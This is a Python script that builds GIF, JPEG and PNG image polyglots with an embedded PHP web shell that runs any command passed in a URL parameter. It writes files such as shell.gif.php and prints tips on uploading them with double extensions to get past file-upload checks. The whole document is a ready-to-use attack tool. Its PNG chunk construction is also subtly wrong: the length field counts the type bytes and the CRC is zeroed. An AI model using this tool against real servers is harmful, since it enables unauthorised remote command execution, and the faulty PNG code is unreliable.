#!/usr/bin/env python3
"""
Polyglot File Generator
Creates files that pass as valid images but contain malicious code
"""

def create_gif_php_polyglot(output_file, php_code):
    """Create GIF-PHP polyglot"""
    with open(output_file, 'wb') as f:
        # GIF89a magic bytes
        f.write(b'GIF89a')
        # PHP code
        f.write(b'\n<?php\n')
        f.write(php_code.encode())
        f.write(b'\n?>\n')
    print(f"[+] Created GIF-PHP polyglot: {output_file}")

def create_jpeg_php_polyglot(output_file, php_code):
    """Create JPEG-PHP polyglot"""
    with open(output_file, 'wb') as f:
        # JPEG magic bytes (FF D8 FF E0)
        f.write(b'\xFF\xD8\xFF\xE0')
        # JFIF header
        f.write(b'\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00')
        # PHP code in comment section
        f.write(b'\xFF\xFE')  # Comment marker
        comment_data = b'\n<?php\n' + php_code.encode() + b'\n?>\n'
        f.write(len(comment_data).to_bytes(2, 'big'))
        f.write(comment_data)
        # End of image marker
        f.write(b'\xFF\xD9')
    print(f"[+] Created JPEG-PHP polyglot: {output_file}")

def create_png_php_polyglot(output_file, php_code):
    """Create PNG-PHP polyglot"""
    with open(output_file, 'wb') as f:
        # PNG magic bytes
        f.write(b'\x89PNG\r\n\x1a\n')
        # IHDR chunk (minimal valid PNG)
        f.write(b'\x00\x00\x00\rIHDR')
        f.write(b'\x00\x00\x00\x01\x00\x00\x00\x01\x08\x06\x00\x00\x00')
        f.write(b'\x1f\x15\xc4\x89')
        # tEXt chunk with PHP code
        php_chunk = b'tEXtComment\x00<?php\n' + php_code.encode() + b'\n?>'
        f.write(len(php_chunk).to_bytes(4, 'big'))
        f.write(php_chunk)
        # CRC (simplified - just zeros)
        f.write(b'\x00\x00\x00\x00')
        # IEND chunk
        f.write(b'\x00\x00\x00\x00IEND\xae\x42\x60\x82')
    print(f"[+] Created PNG-PHP polyglot: {output_file}")

if __name__ == "__main__":
    # Example PHP webshell code
    php_shell = 'system($_GET["cmd"]);'
    
    print("[*] Generating polyglot files...")
    print("[*] PHP Code: " + php_shell)
    print()
    
    create_gif_php_polyglot("shell.gif.php", php_shell)
    create_jpeg_php_polyglot("shell.jpg.php", php_shell)
    create_png_php_polyglot("shell.png.php", php_shell)
    
    print()
    print("[+] Polyglot files created successfully!")
    print("[!] Upload these with double extensions (.gif.php, .jpg.php, .png.php)")
    print("[!] Or try renaming to single extension based on server config")
